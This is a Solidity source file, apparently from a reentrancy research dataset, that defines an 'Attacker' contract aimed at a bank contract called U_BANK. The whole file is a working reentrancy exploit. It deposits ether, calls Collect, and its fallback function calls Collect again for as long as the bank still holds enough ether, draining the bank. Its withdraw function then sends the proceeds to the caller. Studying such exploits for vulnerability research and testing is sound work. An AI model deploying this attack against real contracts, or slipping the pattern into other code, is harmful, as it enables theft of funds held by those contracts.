pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x7541b76cb60f4c60af330c208b0623b7f54bf615.sol";

contract Attacker {
    U_BANK public bank;
    uint public amount;

    constructor(address _bank) public {
        bank = U_BANK(_bank);
    }

    function deposit() public payable {
        amount = msg.value;
        bank.Put.value(msg.value)(0);
    }

    function attack() public {
        bank.Collect(amount);
    }

    function withdraw() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.Collect(amount);
        }
    }
}
